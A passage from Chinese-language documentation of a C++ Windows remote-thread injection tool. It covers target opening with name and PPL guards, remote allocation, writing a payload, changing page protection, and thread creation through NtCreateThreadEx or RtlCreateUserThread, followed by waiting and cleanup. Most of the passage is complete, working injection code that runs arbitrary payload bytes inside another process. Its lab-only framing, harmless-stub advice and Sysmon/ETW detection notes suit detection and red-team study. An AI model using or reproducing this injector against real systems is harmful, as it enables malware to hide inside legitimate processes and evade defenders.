本段先用 `OpenProcess(0x43A)` 打开 `<TARGET_PID>`，失败时按 `ERROR_ACCESS_DENIED`/`ERROR_INVALID_PARAMETER`/其他分别返回 4/1/2，并可选地以 `PROCESS_QUERY_LIMITED_INFORMATION` 回退读取映像名与 `PS_PROTECTION` 细化失败原因；成功后再读取目标映像名拒绝系统关键进程、以 `NtQueryInformationProcess(ProcessProtectionInformation=0x3D)` 拒绝 `Type != 0` 的受保护/PPL 目标，最后用 `IsWow64Process2` 要求注入端与目标有效机器类型均为 `IMAGE_FILE_MACHINE_AMD64`（`0x8664`）且本进程为 64 位。护栏命中返回 1（`E_ARG`），架构不符返回 3（`E_VERIFY`），`IsWow64Process2` 失败按访问被拒返回 4、否则 2；成功时通过 `outProc` 交出进程句柄。

```cpp
// NtCreateThreadEx与RtlCreateUserThread.cpp 第 8/11 段：目标打开、系统映像/PPL 护栏与架构校验
// isBlockedSystemImage：判断小写映像名是否在系统关键进程拒绝名单内。
// 输入 lowerName 为 narrowAscii 处理后的文件名；输出 true 表示命中名单应拒绝，false 表示不在名单内。
// 名单覆盖 system、registry、memcompression、smss/csrss/wininit/services/lsass/winlogon/svchost/lsaiso/dwm。
// 仅按名称匹配，可被改名绕过，只作防误操作护栏，不构成安全边界。
bool isBlockedSystemImage(const std::string& lowerName) {
// 静态拒绝名单：均为系统关键进程或会话/桌面/凭据相关进程，命中后不分配内存、不建线程。
    static const char* kBlocked[] = {
        "system", "registry", "memcompression", "smss.exe", "csrss.exe",
        "wininit.exe", "services.exe", "lsass.exe", "winlogon.exe",
        "svchost.exe", "lsaiso.exe", "dwm.exe"
    };
// 线性比对完整文件名（已小写），命中即返回 true。
    for (const char* b : kBlocked) if (lowerName == b) return true;
    return false;
}
// queryImagePath：读取目标进程的完整映像路径（宽字符）。
// 输入 h 为目标进程句柄（需 PROCESS_QUERY_INFORMATION 或 PROCESS_QUERY_LIMITED_INFORMATION）；
// 输出完整路径，失败返回空串 L""。使用 1024 个 wchar_t 的固定缓冲，路径超长时按 API 失败处理。
std::wstring queryImagePath(HANDLE h) {
// 缓冲 1024 个宽字符并传入容量；QueryFullProcessImageNameW 成功时把实际长度写回 n。
    std::vector<wchar_t> buf(1024, L'\0'); DWORD n = (DWORD)buf.size(); // QUERY_INFORMATION 或 QUERY_LIMITED_INFORMATION
// 失败（权限不足或进程已退出）返回空串，由调用方按空名不命中名单处理。
    if (!QueryFullProcessImageNameW(h, 0, buf.data(), &n)) return L""; return std::wstring(buf.data(), n);
}
// openAndGuard：打开目标进程并依次执行系统映像名护栏、PPL 护栏与 AMD64 架构校验。
// 输入 cfg.pid、已解析的 NativeApis（使用 queryInfoProcess）、日志器与输出守卫 outProc；
// 返回 0 表示全部通过且 outProc 已接管进程句柄；非 0 为退出码：
// OpenProcess 失败按错误码返回 4/1/2，护栏命中返回 1（E_ARG），架构不符返回 3（E_VERIFY），
// IsWow64Process2 失败返回 4（访问被拒）或 2。失败路径均关闭已打开的句柄，不分配内存。
int openAndGuard(const Config& cfg, const NativeApis& api, const Logger& log, HandleGuard& outProc) {
    constexpr DWORD kAccess = PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                              PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_VM_WRITE; // 0x43A
// 打开目标进程；失败按错误码分类：访问被拒 4、参数非法（如 PID 不存在）1、其他 2。
    HANDLE h = OpenProcess(kAccess, FALSE, cfg.pid); if (!h) {
// 失败诊断：为细化原因，尝试用最小权限再开一次句柄读取映像名与保护级别，不分配内存。
        DWORD e = GetLastError(); int rc = (e == ERROR_ACCESS_DENIED) ? 4 : (e == ERROR_INVALID_PARAMETER ? 1 : 2);
// 先取 Win32 错误短名作为基础原因，后续命中护栏或保护级别时追加说明。
        std::string why = winErrName(e);
// 可选回退：仅用 PROCESS_QUERY_LIMITED_INFORMATION(0x1000) 打开目标，读取映像名/保护级别以区分
// “系统关键进程/受保护目标”与普通权限不足；该回退会额外产生一条 Sysmon 10（ProcessAccess）。
// 回退打开成功时：读取映像名，命中系统关键名单则追加 blocked system image 说明。
        HandleGuard limited(OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, cfg.pid)); if (limited.get()) {
            std::string name = narrowAscii(queryImagePath(limited.get()));
// 未命中系统映像名单时，再查 PS_PROTECTION；Type（低 3 位）非 0 说明是受保护/PPL 目标。
            if (isBlockedSystemImage(name)) why += "; blocked system image " + name; else {
// 查询 ProcessProtectionInformation（0x3D），输出 4 字节 PS_PROTECTION 并取回长度。
                CskfPsProtection prot{}; ULONG retLen = 0; char b[16];
                NTSTATUS qst = api.queryInfoProcess(limited.get(), kProtectInfo, &prot, sizeof(prot), &retLen);
// 把 Level 格式化为十六进制写入说明；仅当查询成功且返回至少 1 字节时采信 Type 位。
                std::snprintf(b, sizeof(b), "level=0x%02X", prot.Level);
                if (NtOk(qst) && retLen >= 1 && (prot.Level & 0x07) != 0) why += "; protected/PPL target " + b;
            }
        }
// 写 openprocess.fail（ERROR 级别，rc 与返回码一致），err 为短码加原因；随后返回 rc 退出。
        log.emit(3, "openprocess.fail", rc, "cannot open target process", std::string(shortCode(rc)) + ": " + why);
        return rc;
    }
// 成功打开：把句柄交给调用方的 HandleGuard（覆盖原有句柄），并格式化访问掩码 0x43A 写日志。
    outProc.reset(h); char mask[16], pb[16]; std::snprintf(mask, sizeof(mask), "0x%X", kAccess);
// openprocess.ok（INFO）：记录 PID 与请求的访问掩码，便于与 Sysmon 10 的 GrantedAccess 对照。
    log.emit(1, "openprocess.ok", 0, "process opened: pid=" + std::to_string(cfg.pid) + " access=" + mask);
// 读取目标映像路径并转小写文件名；命中系统关键名单则记 target.reject（E_ARG）并返回 1。
    std::string name = narrowAscii(queryImagePath(h)); if (isBlockedSystemImage(name)) {
        log.emit(3, "target.reject", 1, "blocked system image: " + name, "E_ARG: system critical process");
        return 1;
    }
// 未命中系统关键名单：记 target.info 输出目标映像名，继续检查保护级别。
    log.emit(1, "target.info", 0, "target image: " + name);
// 查询 ProcessProtectionInformation=0x3D 读取 _PS_PROTECTION；Type（Level 低 3 位）非 0 即受保护/PPL。
// 查询失败（旧系统不支持该信息类）只记 WARN 并继续，不当作受保护目标。
// 查询保护级别；retLen 取回实际写入字节数，后续只在查询成功且至少返回 1 字节时判读 Level。
    CskfPsProtection prot{}; ULONG retLen = 0; NTSTATUS qst = api.queryInfoProcess(h, kProtectInfo, &prot, sizeof(prot), &retLen);
// 把 Level 格式化为十六进制；查询成功且返回有效长度时进入判定。
    std::snprintf(pb, sizeof(pb), "0x%02X", prot.Level); if (NtOk(qst) && retLen >= 1) {
// Type 位非 0 表示 Protected 或 ProtectedLight（PPL）：记 protection.reject（E_ARG）并返回 1。
        if ((prot.Level & 0x07) != 0) {
            log.emit(3, "protection.reject", 1, std::string("protected/PPL target: level=") + pb, "E_ARG: protected process guard");
            return 1;
        }
// 未受保护：记 protection.ok 输出 level 值，继续架构校验。
        log.emit(1, "protection.ok", 0, std::string("target not protected: level=") + pb);
// 查询本身失败（非 NT_SUCCESS）：记 WARN 级别 protection.ok（rc=0）并附 NTSTATUS 名称，按不可用继续。
    } else if (!NtOk(qst)) {
        log.emit(2, "protection.ok", 0, "protection query not available", std::string("WARN: ") + ntstatusName(qst));
    }
// 架构校验：IsWow64Process2 对当前进程与目标分别取 processMachine 与 nativeMachine；
// 当 processMachine 为 UNKNOWN 时进程不是 WOW64，有效机器类型取 nativeMachine，否则取 processMachine。
// 任一次 IsWow64Process2 失败：访问被拒归 4，其余归 2，记 arch.fail 并返回。
    USHORT sp = 0, sn = 0, tp = 0, tn = 0; if (!IsWow64Process2(GetCurrentProcess(), &sp, &sn) || !IsWow64Process2(h, &tp, &tn)) {
        int rc = (GetLastError() == ERROR_ACCESS_DENIED) ? 4 : 2;
        log.emit(3, "arch.fail", rc, "IsWow64Process2 failed", std::string(winErrName(GetLastError())));
        return rc;
    }
// 计算双端有效机器类型：processMachine 非 UNKNOWN 表示 WOW64 进程，取 processMachine；否则取 nativeMachine。
    USHORT se = (sp == IMAGE_FILE_MACHINE_UNKNOWN) ? sn : sp; USHORT te = (tp == IMAGE_FILE_MACHINE_UNKNOWN) ? tn : tp;
// 格式化双端机器类型为 0x%04X，供 arch.fail/arch.ok 日志对照。
    char ab[64]; std::snprintf(ab, sizeof(ab), "injector=0x%04X target=0x%04X", se, te);
// 要求注入端与目标均为 IMAGE_FILE_MACHINE_AMD64（0x8664）且本进程指针宽度为 8 字节，否则 E_VERIFY 返回 3。
    if (se != IMAGE_FILE_MACHINE_AMD64 || te != IMAGE_FILE_MACHINE_AMD64 || sizeof(void*) != 8) {
        log.emit(3, "arch.fail", 3, std::string("architecture mismatch: ") + ab, "E_VERIFY: requires AMD64");
        return 3;
    }
// 三项检查全部通过：记 arch.ok 并返回 0，outProc 中的进程句柄保持有效。
    log.emit(1, "arch.ok", 0, std::string("architecture match via IsWow64Process2: ") + ab); return 0;
}
```
条件：见卡头前提；对目标具有 `0x43A` 访问权限，目标非 PPL 且与注入端同为 AMD64；护栏依赖进程名与保护级别，只防误操作，不构成安全边界。
检测/噪声：`OpenProcess(0x43A)` 产生 Sysmon 10（`ProcessAccess`，`GrantedAccess=0x43A`），失败回退会额外产生一条 `GrantedAccess=0x1000` 的 ProcessAccess；护栏拒绝不分配内存、不建线程。

### 9. 线程等待与退出码判读

`waitAndInterpret` 以 `WaitForSingleObject(hThread, wait_ms)` 等待远程线程，正常返回 `WAIT_OBJECT_0` 时用 `GetExitCodeThread` 取退出码并记 `thread.exited`，退出码非 0 仅以 WARN 记录、返回值仍为 0；超时或等待失败时探测线程是否仍为 `STILL_ACTIVE`（259 有歧义，按保守处理），仍运行则调用 `rm.disarm()` 跳过远程页释放并返回 2（`E_TIMEOUT`/`E_INTERNAL`），已结束则清理并按超时竞态返回 0、等待 API 失败返回 2。返回值 0 表示线程已终止、调用方可安全 `VirtualFreeEx`，非 0 表示必须跳过释放并作为进程退出码。

```cpp
// NtCreateThreadEx与RtlCreateUserThread.cpp 第 9/11 段：线程等待与退出码判读
// waitAndInterpret：等待远程线程结束并判读退出码，决定是否可安全释放远程页。
// 输入线程句柄 hThread、cfg.waitMs、日志器与远程内存守卫 rm；
// 返回 0 表示线程已终止、调用方可 VirtualFreeEx 释放；非 0（固定为 2）表示跳过释放并作为退出码。
// 失败/分支：WAIT_OBJECT_0 时取退出码记 thread.exited（非 0 码只记 WARN，仍返回 0）；
// WAIT_TIMEOUT 或 WAIT_FAILED 时探测线程状态，仍为 STILL_ACTIVE（259）则 disarm 守卫、记 cleanup.skip 并返回 2。
int waitAndInterpret(HANDLE hThread, const Config& cfg, const Logger& log, RemoteMemGuard& rm) {
// 带超时等待线程对象；返回 WAIT_OBJECT_0 表示线程已终止，WAIT_TIMEOUT 表示超时，其他为等待失败。
    DWORD wr = WaitForSingleObject(hThread, cfg.waitMs), code = 0; if (wr == WAIT_OBJECT_0) {
// 正常终止：取线程退出码；GetExitCodeThread 失败只记 WARN（thread.probe），仍按已终止处理返回 0。
        if (!GetExitCodeThread(hThread, &code))
            log.emit(2, "thread.probe", 2, "GetExitCodeThread failed after wait", std::string("WARN: ") + winErrName(GetLastError()));
        else {
// 取码成功：按退出码是否为 0 选择 INFO 或 WARN 级别记录 thread.exited，rc 仍为 0。
            char b[16]; std::snprintf(b, sizeof(b), "0x%X", code);
            log.emit(code == 0 ? 1 : 2, "thread.exited", 0, std::string("remote thread exited: code=") + b);
        }
        return 0;
    }
// 超时或等待失败分支：STILL_ACTIVE=259 同时可能是线程真实退出码，存在歧义，按保守策略处理；
// 调用 GetExitCodeThread 探测：取码失败或等于 STILL_ACTIVE 都视为线程仍可能在运行。
// 探测线程状态：got 为 false（取码失败）或 code==STILL_ACTIVE 时视为仍运行，绝不能释放代码页。
    bool got = GetExitCodeThread(hThread, &code); bool running = !got || code == STILL_ACTIVE;
// 超时：按 running 区分 rc（2 或 0）与消息，running 时 err 记 E_TIMEOUT。
    if (wr == WAIT_TIMEOUT)
        log.emit(2, "thread.wait", running ? 2 : 0,
                 running ? "wait timed out: thread may still be running" : "wait timed out but thread already exited",
                 running ? "E_TIMEOUT" : ""); else
// 非超时（即 WAIT_FAILED 等）：记 ERROR 级别 thread.wait（rc=2，E_INTERNAL）并附 GetLastError 名称。
        log.emit(3, "thread.wait", 2, "WaitForSingleObject failed", std::string("E_INTERNAL: ") + winErrName(GetLastError()));
// 线程仍可能运行：解除守卫释放责任并记 cleanup.skip（ERROR），返回 2 由调用方跳过 VirtualFreeEx。
    if (running) {
        rm.disarm(); log.emit(3, "cleanup.skip", 2, "remote allocation kept to avoid crashing running thread",
                 wr == WAIT_TIMEOUT ? "E_TIMEOUT" : "E_INTERNAL"); return 2;
    }
// 线程实际已结束（超时边界竞态或等待失败但已终止）：格式化退出码并记 thread.exited（INFO）。
    char b[16]; std::snprintf(b, sizeof(b), "0x%X", code);
    log.emit(1, "thread.exited", 0, std::string("remote thread exited after wait race: code=") + b);
// 超时竞态且已结束按成功返回 0（可安全释放）；等待 API 本身失败返回 2。
    return wr == WAIT_TIMEOUT ? 0 : 2; // 超时边界竞态且已结束按成功清理；等待 API 失败归 2
}
```
条件：见卡头前提；`--wait-ms` 取值 100–600000，不使用 `INFINITE`，避免桩异常时无限挂起。
检测/噪声：等待与取退出码不产生新的目标侧事件；`thread.exited`/`thread.wait`/`thread.probe` 为本程序日志，超时且线程仍运行时记 `cleanup.skip` 并保留远程可执行页。

### 10. 远程分配、写入、保护变更与线程创建

`runInjection` 按调用链执行远程注入：`NtAllocateVirtualMemoryEx` 分配 `MEM_COMMIT|MEM_RESERVE` 私有页（`rw-then-rx` 初始 `PAGE_READWRITE`，`rwx` 直接 `PAGE_EXECUTE_READWRITE`），`NtWriteVirtualMemory` 写入桩并核对 `written`，`rw-then-rx` 模式再以 `NtProtectVirtualMemory` 改为 `PAGE_EXECUTE_READ` 并 `FlushInstructionCache`，然后按 `--api` 调用 11 参数 `NtCreateThreadEx` 或 10 参数 `RtlCreateUserThread`（入口与参数均为远程基址，`--suspend` 时带挂起标志），需要时用 `NtResumeThread` 恢复，随后交给 `waitAndInterpret` 等待，只有线程确认终止才 `VirtualFreeEx(..., MEM_RELEASE)` 释放。各步失败按 `rcFromNtStatus` 返回 2/3/4 并记对应事件；远程页由 `RemoteMemGuard` 兜底释放，线程与进程句柄由 `HandleGuard` 逆序关闭；恢复失败时尝试 `NtTerminateThread` 清理挂起线程。

```cpp
// NtCreateThreadEx与RtlCreateUserThread.cpp 第 10/11 段：远程分配、写入、保护变更与线程创建
// runInjection：按卡头调用链完成远程分配、写入、保护变更、线程创建、可选恢复、等待与释放。
// 输入 cfg、已解析的 NativeApis、日志器与已加载的桩载荷；返回 0 表示线程已终止且远程页已释放，
// 非 0 为退出码分类（1/2/3/4，见各失败分支）。所有提前返回路径由 HandleGuard 关闭线程/进程句柄，
// 由 RemoteMemGuard 在析构时释放已分配远程页（除非因线程仍运行被 disarm 或已显式释放）。
int runInjection(const Config& cfg, NativeApis& api, const Logger& log, std::vector<uint8_t>& payload) {
// 第一步：打开目标并执行系统映像名、PPL 与架构护栏；失败直接返回对应退出码，尚未分配任何远程内存。
    HandleGuard proc; int rc = openAndGuard(cfg, api, log, proc);
    if (rc != 0) return rc;
// 第二步：NtAllocateVirtualMemoryEx 分配远程私有内存。BaseAddress 传 nullptr 由系统选址并写回 base，
// RegionSize 输入请求字节数、输出按页取整后的实际大小；扩展参数传 nullptr, 0 表示普通私有保留/提交分配。
// 基址输出初始化为 nullptr，区域大小初始为载荷长度（内核按页向上取整写回）。
    PVOID base = nullptr; SIZE_T regionSize = payload.size();
// 初始页保护：rwx 模式直接 PAGE_EXECUTE_READWRITE(0x40)，rw-then-rx 模式先 PAGE_READWRITE(0x04)。
    ULONG initProt = (cfg.mode == "rwx") ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE;
// 调用 7 参数分配：MEM_COMMIT|MEM_RESERVE 一次完成保留与提交，失败不产生可释放区域。
    NTSTATUS st = api.allocEx(proc.get(), &base, &regionSize,
                              MEM_COMMIT | MEM_RESERVE, initProt, nullptr, 0);
// 格式化 NTSTATUS 为 0x%08X；非 NT_SUCCESS 或未返回基址都视为失败，按 rcFromNtStatus 返回并记 alloc.fail。
    char sb[20], ab[32]; std::snprintf(sb, sizeof(sb), "0x%08X", (uint32_t)st); if (!NtOk(st) || !base) {
        rc = rcFromNtStatus(st); log.emit(3, "alloc.fail", rc, "NtAllocateVirtualMemoryEx failed: status=" + std::string(sb),
                 std::string(shortCode(rc)) + ": " + ntstatusName(st)); return rc;
    }
// 分配成功：用 RemoteMemGuard 接管 base/regionSize，确保后续任何提前返回或异常都会释放远程页；
// 同时记录 alloc.ok（含初始保护、基址、载荷大小与内核返回的 region_size）。
    RemoteMemGuard rm(proc.get(), base, regionSize); std::snprintf(ab, sizeof(ab), "%p", base);
    log.emit(1, "alloc.ok", 0, "remote memory allocated: ntstatus=" + std::string(sb) +
             " protect=" + (cfg.mode == "rwx" ? "PAGE_EXECUTE_READWRITE (0x40)" : "PAGE_READWRITE (0x04)") +
             " base=" + ab + " size=" + std::to_string(payload.size()) +
             " region_size=" + std::to_string(regionSize));
// 第三步：NtWriteVirtualMemory 写入桩字节。直接返回 NTSTATUS，不经过 GetLastError；
// 即使成功也须核对 written == payload.size()，短写按 E_VERIFY 退出 3。
// 调用 5 参数写入：目标进程句柄、远程基址、本地缓冲、载荷长度与输出实际写入字节数。
    SIZE_T written = 0; st = api.writeVm(proc.get(), base, payload.data(), payload.size(), &written);
// 写入失败：按 rcFromNtStatus 分类返回并记 write.fail（err 带短码与 NTSTATUS 名称）。
    std::snprintf(sb, sizeof(sb), "0x%08X", (uint32_t)st); if (!NtOk(st)) {
        rc = rcFromNtStatus(st); log.emit(3, "write.fail", rc, "NtWriteVirtualMemory failed: status=" + std::string(sb),
                 std::string(shortCode(rc)) + ": " + ntstatusName(st)); return rc;
    }
// 写入成功但字节数不足：记 write.fail（E_VERIFY）并返回 3；RemoteMemGuard 析构时释放已分配页。
    if (written != payload.size()) {
        log.emit(3, "write.fail", 3, "NtWriteVirtualMemory short write",
                 "E_VERIFY: written=" + std::to_string(written) + " expected=" + std::to_string(payload.size()));
        return 3;
    }
// 写入完整：记 write.ok（INFO），bytes 字段记录实际写入字节数。
    log.emit(1, "write.ok", 0, "shellcode written: ntstatus=" + std::string(sb), "", (long long)written);
// 第四步（仅 rw-then-rx）：NtProtectVirtualMemory 把页从 PAGE_READWRITE 改为 PAGE_EXECUTE_READ(0x20)；
// BaseAddress/RegionSize 为 in/out 指针（内核按页取整），旧保护写入 oldProt 供日志核对。
    if (cfg.mode == "rw-then-rx") {
// 局部拷贝基址与大小作为 in/out 参数，避免内核按页取整的结果覆盖外层变量；oldProt 输出旧保护。
        PVOID pbase = base; SIZE_T psize = payload.size(); ULONG oldProt = 0;
// 调用保护变更：失败时页仍为 PAGE_READWRITE，不降级为在 RW 页执行，直接返回由守卫释放。
        st = api.protectVm(proc.get(), &pbase, &psize, PAGE_EXECUTE_READ, &oldProt);
// 保护变更失败：按 rcFromNtStatus 返回并记 protect.fail；页保持 RW，不执行。
        std::snprintf(sb, sizeof(sb), "0x%08X", (uint32_t)st); if (!NtOk(st)) {
            rc = rcFromNtStatus(st); log.emit(3, "protect.fail", rc, "NtProtectVirtualMemory failed: status=" + std::string(sb),
                     std::string(shortCode(rc)) + ": " + ntstatusName(st)); return rc; // 页保持 PAGE_READWRITE，由 rm 析构释放，不降级在 RW 页执行
        }
// 成功：格式化旧保护值，记 protect.ok 输出 old 与新保护 0x20（PAGE_EXECUTE_READ）。
        char ob[16]; std::snprintf(ob, sizeof(ob), "0x%X", oldProt);
        log.emit(1, "protect.ok", 0, "protection changed: ntstatus=" + std::string(sb) +
                 " old=" + ob + " new=0x20 (PAGE_EXECUTE_READ)");
// rwx 模式跳过保护变更，只记 protect.skip（INFO），页在整个生命周期保持 RWX。
    } else log.emit(1, "protect.skip", 0, "rwx mode: no protection change");
// 第五步：修改目标代码页后刷新指令缓存，确保目标 CPU 看到新写入的桩字节；
// 失败只记 flush.warn（WARN）并继续，不改变主流程与退出码。
// FlushInstructionCache 按进程句柄、基址与长度刷新；失败时记 WARN 与 Win32 错误名，继续建线程。
    if (!FlushInstructionCache(proc.get(), base, payload.size()))
        log.emit(2, "flush.warn", 0, "FlushInstructionCache failed, continuing", std::string("WARN: ") + winErrName(GetLastError()));
    else log.emit(1, "flush.ok", 0, "instruction cache flushed");
// 第六步：按 --api 选择两条原生线程创建路径，入口 StartRoutine/StartAddress 与参数 Argument/StartParameter
// 都传远程基址 base（x64 下新线程 rip=base 且 rcx=base）；--suspend 时附加挂起标志。
// 线程句柄输出初始化为 nullptr；flags 仅在 --suspend 时取 THREAD_CREATE_FLAGS_CREATE_SUSPENDED(0x1)。
    HANDLE hThread = nullptr; ULONG flags = cfg.suspend ? kSuspended : 0UL;
// NtCreateThreadEx：11 参数（THREAD_ALL_ACCESS、无对象属性、目标进程、入口=参数=base、flags、栈参数 0、AttributeList=nullptr）。
    CskfClientId cid{}; if (cfg.api == "ntcreatethreadex")
        st = api.createThreadEx(&hThread, THREAD_ALL_ACCESS, nullptr, proc.get(),
                                base, base, flags, 0, 0, 0, nullptr); // 11 参数
    else
// RtlCreateUserThread：10 参数（无安全描述符、CreateSuspended 为 BOOLEAN、默认栈、入口=参数=base、输出句柄与 CLIENT_ID）。
        st = api.rtlCreateUserThread(proc.get(), nullptr, cfg.suspend ? TRUE : FALSE,
                                     0, 0, 0, base, base, &hThread, &cid); // 10 参数
// 线程创建失败（非 NT_SUCCESS 或未返回句柄）：按 rcFromNtStatus 返回并记 thread.create_fail，守卫释放远程页。
    std::snprintf(sb, sizeof(sb), "0x%08X", (uint32_t)st); if (!NtOk(st) || !hThread) {
        rc = rcFromNtStatus(st); log.emit(3, "thread.create_fail", rc,
                 std::string("remote thread creation failed via ") +
                 (cfg.api == "ntcreatethreadex" ? "NtCreateThreadEx: status=" : "RtlCreateUserThread: status=") + sb,
                 std::string(shortCode(rc)) + ": " + ntstatusName(st)); return rc;
    }
// 创建成功：HandleGuard 接管线程句柄，取线程 ID 并格式化 tid/start/flags，记 thread.created（INFO）。
    HandleGuard threadGuard(hThread); DWORD tid = GetThreadId(hThread);
    char tb[64]; std::snprintf(tb, sizeof(tb), "tid=%lu start=%p flags=0x%X",
                               (unsigned long)tid, base, cfg.suspend ? 1U : 0U);
    log.emit(1, "thread.created", 0, std::string("remote thread created via ") +
             (cfg.api == "ntcreatethreadex" ? "NtCreateThreadEx: ntstatus=" : "RtlCreateUserThread: ntstatus=") +
             sb + " " + tb);
// 第七步（仅 --suspend）：用 NtResumeThread 恢复挂起线程；失败时按 rcFromNtStatus 记 thread.resume_fail，
// 并尝试用 NtTerminateThread（若已解析）结束尚未执行的挂起线程，随后返回由守卫释放远程页。
    if (cfg.suspend) {
// 调用 2 参数恢复，prev 输出此前的挂起计数；非 NT_SUCCESS 进入清理分支。
        ULONG prev = 0; NTSTATUS rst = api.resumeThread(hThread, &prev);
// 恢复失败：记 thread.resume_fail（err 带短码与 NTSTATUS 名），终止状态用 STATUS_CANCELLED(0xC0000120)。
        std::snprintf(sb, sizeof(sb), "0x%08X", (uint32_t)rst); if (!NtOk(rst)) {
            rc = rcFromNtStatus(rst); log.emit(3, "thread.resume_fail", rc, "NtResumeThread failed: status=" + std::string(sb),
                     std::string(shortCode(rc)) + ": " + ntstatusName(rst));
// 尽力终止挂起线程；terminateThread 为非必需导出，缺失时跳过，仍由返回路径释放远程页并关闭句柄。
            if (api.terminateThread) api.terminateThread(hThread, (NTSTATUS)0xC0000120L); // STATUS_CANCELLED
            return rc;
        }
// 恢复成功：记 thread.resumed（INFO），输出 NTSTATUS 与恢复前的挂起计数。
        log.emit(1, "thread.resumed", 0, "thread resumed: ntstatus=" + std::string(sb) +
                 " previous_suspend_count=" + std::to_string(prev));
    }
// 第八步：等待线程并判读退出码；返回非 0 表示线程仍可能运行，必须跳过释放直接返回。
    rc = waitAndInterpret(hThread, cfg, log, rm); if (rc != 0) return rc;
// 第九步：正常清理。线程已终止后显式 VirtualFreeEx(..., MEM_RELEASE) 释放整块远程分配（dwSize 必须为 0）；
// 成功后 disarm 守卫防止析构二次释放，随后局部守卫按 thread -> proc 逆序关闭句柄。
// 释放失败时区分目标状态：目标已退出（GetExitCodeProcess 非 STILL_ACTIVE）则内存由系统回收，记 WARN 返回 0。
    if (!VirtualFreeEx(proc.get(), base, 0, MEM_RELEASE)) {
        DWORD e = GetLastError(); DWORD pc = 0; if (GetExitCodeProcess(proc.get(), &pc) && pc != STILL_ACTIVE) {
            log.emit(2, "cleanup.freed", 0, "VirtualFreeEx failed after target exited; memory reclaimed by OS",
                     std::string("WARN: ") + winErrName(e)); return 0;
        }
// 目标仍存活却释放失败：记 cleanup.freed（ERROR，E_INTERNAL）并返回 2；守卫仍 armed，析构会再试一次释放。
        log.emit(3, "cleanup.freed", 2, "VirtualFreeEx failed while target still alive",
                 std::string("E_INTERNAL: ") + winErrName(e)); return 2;
    }
// 释放成功：disarm 守卫并记 cleanup.freed（INFO），返回 0 结束注入流程。
    rm.disarm(); log.emit(1, "cleanup.freed", 0, "remote allocation released with MEM_RELEASE");
    return 0;
}
```
条件：见卡头前提；仅已授权隔离靶场或自有测试进程；目标与注入端同为 AMD64，桩为自备无害测试桩（如 `31 C0 C3`）；`--mode` 与 `--api` 决定保护变更与线程创建路径。
检测/噪声：`OpenProcess` 见前段；`NtAllocateVirtualMemoryEx`/`NtWriteVirtualMemory`/`NtProtectVirtualMemory`/`NtResumeThread` 可能出现在 ETW-TI 的 `ALLOCVM`/`WRITEVM`/`PROTECTVM`/`SUSPENDRESUME_THREAD`，原生 `NtCreateThreadEx`/`RtlCreateUserThread` 不保证触发 Sysmon 8，但目标进程会出现 `MEM_PRIVATE` 可执行页与新增线程；`stderr` 日志记录远程基址、保护属性、线程 ID 与退出码。

### 11. 主入口与异常兜底

`main` 先按编译期默认日志级别构造 `Logger`，再调用 `resolveConfig` 合并配置：`--help` 打印用法并退出 0，`--selftest` 只执行载荷读取与 `ntdll` 导出解析并输出 `selftest.begin`/`selftest.ok`，不打开进程、不分配内存、不建线程；正常路径依次读取载荷、解析导出并进入 `runInjection`。顶层 `try/catch` 捕获 `std::exception` 与未知异常，记 `fatal` 并以 2（`E_INTERNAL`）退出，避免未捕获异常导致进程异常终止码。

```cpp
// NtCreateThreadEx与RtlCreateUserThread.cpp 第 11/11 段：主入口与异常兜底
} // namespace
// main：程序入口。先按编译期默认日志级别创建 Logger，再解析配置并按 --help/--selftest/正常路径分派；
// 输入 argc/argv 命令行；返回值 0 成功或 --help/--selftest 成功，1/2/3/4 为各类失败退出码。
// 失败分支：resolveConfig 非 0 直接返回其退出码；载荷读取或导出解析失败返回对应码；
// 顶层 catch 捕获 std::exception 与未知异常，记 fatal（rc=2，E_INTERNAL）并返回 2。
int main(int argc, char** argv) {
// 初值来自编译期默认宏；若宏值非法则回退 INFO(1)，resolveConfig 成功后按最终 <LOG_LEVEL> 重建。
    int lvl = levelFromName(CSKF_LOG_LEVEL_DEFAULT); Logger log(lvl < 0 ? 1 : lvl); // 初值来自编译宏；resolveConfig 后按最终 <LOG_LEVEL> 重建
// 用 try 包住整个流程，避免 JSON/路径转换等抛出的 std::exception 导致未捕获异常终止码。
    try {
// 合并四层配置并校验；失败时 resolveConfig 已写 fatal 日志，直接以其退出码结束。
        Config cfg; int rc = resolveConfig(argc, argv, cfg, log);
// --help：打印用法并退出 0（resolveConfig 遇到 --help 会提前返回 0，不读配置）。
        if (rc != 0) return rc; if (cfg.help) { printHelp(); return 0; }
// --selftest：只读取并校验桩文件、解析 ntdll 导出，写 selftest.begin/selftest.ok；
// 不调用 OpenProcess、不分配内存、不创建线程，任一失败直接返回对应退出码。
        if (cfg.selftest) {
// 记录 selftest.begin（INFO），声明不访问进程；随后复用正常路径的载荷读取与导出解析。
            log.emit(1, "selftest.begin", 0, "offline selftest: no process access"); std::vector<uint8_t> payload;
// 读取桩文件失败按 loadPayload 的退出码返回；成功不打印桩内容，只由 loadPayload 记录字节数。
            rc = loadPayload(cfg, log, payload); if (rc != 0) return rc;
// 解析 ntdll 导出；必需导出缺失返回 3，自检不进入目标操作。
            NativeApis api; rc = resolveApis(api, cfg, log);
// 自检通过：记 selftest.ok 并返回 0。
            if (rc != 0) return rc; log.emit(1, "selftest.ok", 0, "selftest passed: config, payload and ntdll exports valid");
            return 0;
        }
// 正常路径：先读取桩文件，再解析 ntdll 导出，最后进入 runInjection；任一步失败立即返回。
        std::vector<uint8_t> payload; rc = loadPayload(cfg, log, payload);
        if (rc != 0) return rc; NativeApis api;
        rc = resolveApis(api, cfg, log); if (rc != 0) return rc;
// 注入流程返回 0（线程终止且远程页已释放）或 2/3/4 等失败码，直接作为进程退出码。
        return runInjection(cfg, api, log, payload);
// 兜底异常分支：捕获 std::exception，记 fatal（ERROR，rc=2，E_INTERNAL）并带 e.what() 截断后信息。
    } catch (const std::exception& e) {
        log.emit(3, "fatal", 2, std::string("unhandled std::exception: ") + e.what(), "E_INTERNAL");
        return 2;
// 捕获非 std::exception 的未知异常，同样记 fatal 并返回 2，避免进程以异常终止码退出。
    } catch (...) {
        log.emit(3, "fatal", 2, "unhandled unknown exception", "E_INTERNAL"); return 2;
    }
}
```
条件：见卡头前提；程序入口 `main(int, char**)` 的命令行与环境变量按 Windows ANSI 代码页传入，非 ASCII 路径建议经 JSON 配置提供。
检测/噪声：进程启动本身可由 Sysmon 1/4688 记录命令行；`--selftest` 与 `--help` 不访问目标进程，正常路径的遥测见前段。

